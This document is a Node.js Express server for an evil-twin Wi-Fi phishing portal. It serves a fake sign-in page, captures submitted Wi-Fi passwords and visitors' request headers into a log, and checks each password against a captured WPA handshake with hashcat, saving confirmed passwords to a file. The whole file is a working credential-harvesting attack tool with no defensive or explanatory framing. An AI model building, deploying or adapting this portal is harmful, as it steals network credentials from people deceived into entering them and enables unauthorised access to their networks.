const express = require('express');
const path = require('path');
const { exec, execSync } = require("child_process");
const fs = require("fs").promises; // Use Promise version of fs
const fsSync = require("fs"); // Keep sync for streams if needed

const app = express();
const PORT = process.env.PORT || 3000;
const logFilePath = path.join(__dirname, "server.log");
const correctPassPath = path.join(__dirname, "CorrectPassword.txt");
const handshakeFile = path.join(__dirname, "wifi.hc22000");

// Middleware
app.use(express.json());
app.use(express.urlencoded({ extended: true }));
app.use(express.static(path.join(__dirname, 'public')));

// Helper: Get timestamp for console logs
const getConsoleTime = () => new Date().toLocaleTimeString();

// Helper: Check dependencies on startup
function checkDependencies() {
    if (!fsSync.existsSync(handshakeFile)) {
        console.error(`[${getConsoleTime()}] ❌ CRITICAL: Handshake file 'wifi.hc22000' not found!`);
        process.exit(1);
    }
    try {
        execSync("hashcat --version", { stdio: 'ignore' });
    } catch (e) {
        console.error(`[${getConsoleTime()}] ❌ CRITICAL: 'hashcat' is not installed or not in PATH.`);
        process.exit(1);
    }
    console.log(`[${getConsoleTime()}] ✅ Dependencies checked: hashcat and handshake file present.`);
}

// Helper: Sleep for realistic delay
const sleep = (ms) => new Promise(resolve => setTimeout(resolve, ms));

// Serve signin page
app.get('/signin', (req, res) => {
    res.sendFile(path.join(__dirname, 'public', 'index.html'));
});

// Helper function to append logs safely
async function appendLog(data) {
    try {
        await fs.appendFile(logFilePath, JSON.stringify(data) + "\n");
    } catch (err) {
        console.error(`[${getConsoleTime()}] ❌ Failed to write log:`, err);
    }
}

// Handle password attempts
app.post("/log-data", async (req, res) => {
    const pass = req.body.wifipassword;
    const headers = req.headers;
    const timestamp = new Date().toLocaleString();

    console.log(`[${getConsoleTime()}] 📩 Received password attempt: ${pass}`);

    // Simulate network latency (1-3 seconds)
    const randomDelay = Math.floor(Math.random() * 2000) + 1000;
    await sleep(randomDelay);

    // 1. Validation
    if (!pass || pass.length < 8) {
        await appendLog({
            WiFiPassword: pass,
            CorrectPassword: false,
            DateAndTime: timestamp,
            Headers: headers
        });
        console.log(`[${getConsoleTime()}] ❌ Incorrect password attempt (Too short)`);
        return res.status(401).json({ message: "Incorrect password" });
    }

    try {
        // 2. Check if password was already found previously (Caching)
        let alreadyFound = false;
        try {
            const knownPass = await fs.readFile(correctPassPath, "utf8");
            if (knownPass.trim() === pass) {
                alreadyFound = true;
            }
        } catch (err) {
            // If file doesn't exist, ignore error and continue
            if (err.code !== 'ENOENT') console.error(`[${getConsoleTime()}] Cache read error:`, err);
        }

        if (alreadyFound) {
            console.log(`[${getConsoleTime()}] ✅ Correct password (Cached)`);
            await appendLog({
                WiFiPassword: pass,
                CorrectPassword: true,
                CachedPassword: true,
                DateAndTime: timestamp,
                Headers: headers
            });
            return res.status(200).json({ message: "Successfully signed in!" });
        }

        // 3. Prepare unique file for this request (Fixes Race Condition)
        const uniqueID = Date.now() + "_" + Math.floor(Math.random() * 1000);
        const tempPassFile = path.join(__dirname, `passwd_${uniqueID}.txt`);
        const statusFile = path.join(__dirname, `status_${uniqueID}.txt`);

        await fs.writeFile(tempPassFile, pass);

        // 4. Run Command
        const command = `hashcat -m 22000 -a 0 ${handshakeFile} ${tempPassFile} --outfile ${statusFile} --outfile-format 2 --potfile-disable`;

        exec(command, async (error, stdout, stderr) => {
            let correctPassword = false;

            // Check if the output file exists and has content
            try {
                // Check if file exists first
                try {
                    await fs.access(statusFile);
                } catch (e) {
                    // File doesn't exist, which means hashcat didn't crack it (or failed)
                    throw { code: 'ENOENT' };
                }

                const statusData = await fs.readFile(statusFile, "utf8");

                // If the file contains the password (or just exists with content given we requested output), it's cracked
                if (statusData && statusData.trim().length > 0) {
                    const crackedPass = statusData.trim();
                    // Double check if the cracked password matches what we sent (it should)
                    // hashcat output format 3 makes it just print the password
                    if (crackedPass === pass) {
                        correctPassword = true;
                        // Save to known passwords
                        await fs.writeFile(correctPassPath, pass);
                    }
                }
            } catch (readErr) {
                // ENOENT is expected if password wasn't found
                if (readErr.code !== 'ENOENT') console.error(`[${getConsoleTime()}] Error checking crack status:`, readErr);
            }

            // 5. Cleanup temporary files
            try {
                await fs.unlink(tempPassFile);
                // Only try to unlink statusFile if it was created
                try { await fs.unlink(statusFile); } catch (e) { }
            } catch (cleanupErr) {
                console.error(`[${getConsoleTime()}] Cleanup warning:`, cleanupErr.message);
            }

            // 6. Log result
            await appendLog({
                WiFiPassword: pass,
                CorrectPassword: correctPassword,
                CachedPassword: false,
                DateAndTime: timestamp,
                Headers: headers
            });

            // 7. Send Final Response
            if (correctPassword) {
                console.log(`[${getConsoleTime()}] ✅ Correct password attempt (Verified by hashcat)`);
                return res.status(200).json({ message: "Successfully signed in!" });
            } else {
                console.log(`[${getConsoleTime()}] ❌ Incorrect password attempt`);
                return res.status(401).json({ message: "Incorrect password" });
            }
        });

    } catch (err) {
        console.error(`[${getConsoleTime()}] Server Error:`, err);
        return res.status(500).json({ error: "Internal Server Error" });
    }
});

// Redirect all other traffic to signin
app.use((req, res) => {
    res.redirect(301, '/signin');
});

// Perform startup checks
checkDependencies();

app.listen(PORT, () => {
    console.log(`[${getConsoleTime()}] 🚀 Server is running on port ${PORT}...`);
    console.log(`[${getConsoleTime()}] 🌐 Open http://localhost:${PORT} to test.`);
});
